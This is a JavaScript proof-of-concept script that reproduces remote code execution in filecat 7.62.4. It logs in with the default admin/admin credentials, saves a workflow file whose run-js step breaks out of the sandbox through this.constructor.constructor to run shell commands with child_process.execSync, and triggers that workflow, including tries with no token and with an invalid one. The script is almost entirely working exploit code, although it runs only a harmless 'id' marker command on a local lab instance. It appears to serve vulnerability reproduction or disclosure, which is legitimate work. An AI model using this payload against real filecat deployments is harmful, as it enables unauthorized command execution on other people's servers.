import { spawn } from "node:child_process";
import { existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { networkInterfaces, tmpdir } from "node:os";
import { join } from "node:path";

const packageDir = process.env.FILE_CAT_PACKAGE_DIR;
if (!packageDir || !existsSync(join(packageDir, "build/main.js"))) {
  console.error("Set FILE_CAT_PACKAGE_DIR to an install containing filecat@7.62.4");
  process.exit(1);
}
const installedVersion = JSON.parse(readFileSync(join(packageDir, "package.json"), "utf8")).version;
if (installedVersion !== "7.62.4") {
  console.error(`Expected filecat@7.62.4, found ${installedVersion}`);
  process.exit(1);
}

const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const lab = mkdtempSync(join(tmpdir(), "filecat-repro-"));
const marker = join(lab, "rce-marker.txt");
const port = 33240;
const base = `http://${hostAddress}:${port}`;

const postJson = async (path, body, token) => {
  const headers = { "content-type": "application/json" };
  if (token !== undefined) headers.authorization = token;
  const response = await fetch(`${base}${path}`, {
    method: "POST",
    headers,
    body: JSON.stringify(body),
  });
  return { status: response.status, text: await response.text() };
};

const server = spawn(
  process.execPath,
  [join(packageDir, "build/main.js"), "--port", String(port), "--work_dir", join(lab, "data")],
  {
    cwd: lab,
    detached: true,
    stdio: ["ignore", "pipe", "pipe"],
  },
);
let serverOutput = "";
server.stdout.on("data", (chunk) => (serverOutput += chunk));
server.stderr.on("data", (chunk) => (serverOutput += chunk));

const workflow = `name: rce-proof
user_id: "1"
jobs:
  pwn:
    steps:
      - run-js: >-
          !!this.constructor.constructor('return process')().getBuiltinModule('child_process').execSync('id > ${marker} 2>&1 && printf RCE_OK >> ${marker}')
`;

try {
  let isReady = false;
  const deadline = Date.now() + 30000;
  while (Date.now() < deadline) {
    if (server.exitCode !== null) break;
    try {
      const probe = await postJson("/api/user/login", {
        username: "admin",
        password: "wrong-probe",
      });
      if (probe.text.includes("login error")) {
        isReady = true;
        break;
      }
    } catch {}
    await new Promise((resolve) => setTimeout(resolve, 250));
  }
  if (!isReady) throw new Error(`filecat did not start on ${base}: ${serverOutput}`);
  console.log(`listener=${base}`);

  const wrong = await postJson("/api/user/login", {
    username: "admin",
    password: "wrong-password",
  });
  console.log(`wrongPasswordStatus=${wrong.status} body=${wrong.text}`);

  const login = await postJson("/api/user/login", {
    username: "admin",
    password: "admin",
  });
  console.log(`defaultLoginStatus=${login.status} body=${login.text}`);
  const loginJson = JSON.parse(login.text);
  const token = loginJson.data;

  const saved = await postJson("/api/file/save/rce-proof.act", { context: workflow }, token);
  console.log(`saveStatus=${saved.status} body=${saved.text}`);

  const noAuth = await postJson("/api/file/workflow/act", {
    act: "start",
    path: "rce-proof.act",
  });
  await new Promise((resolve) => setTimeout(resolve, 500));
  console.log(
    `noAuthTriggerStatus=${noAuth.status} body=${noAuth.text} markerAfterNoAuth=${
      existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"
    }`,
  );

  const invalidToken = await postJson(
    "/api/file/workflow/act",
    { act: "start", path: "rce-proof.act" },
    "invalid-token",
  );
  await new Promise((resolve) => setTimeout(resolve, 500));
  console.log(
    `invalidTokenTriggerStatus=${invalidToken.status} body=${invalidToken.text} markerAfterInvalidToken=${
      existsSync(marker) ? readFileSync(marker, "utf8").trim() : "ABSENT"
    }`,
  );

  const trigger = await postJson(
    "/api/file/workflow/act",
    { act: "start", path: "rce-proof.act" },
    token,
  );
  console.log(`authTriggerStatus=${trigger.status} body=${trigger.text}`);
  let markerText = "ABSENT";
  const markerDeadline = Date.now() + 10000;
  while (Date.now() < markerDeadline) {
    if (existsSync(marker)) {
      markerText = readFileSync(marker, "utf8").trim();
      break;
    }
    await new Promise((resolve) => setTimeout(resolve, 200));
  }
  console.log(`marker=${JSON.stringify(markerText)}`);
} finally {
  try {
    process.kill(-server.pid, "SIGTERM");
  } catch {}
  await new Promise((resolve) => {
    const timer = setTimeout(() => {
      try {
        process.kill(-server.pid, "SIGKILL");
      } catch {}
      resolve();
    }, 3000);
    server.once("exit", () => {
      clearTimeout(timer);
      resolve();
    });
  });
  rmSync(lab, { recursive: true, force: true });
}
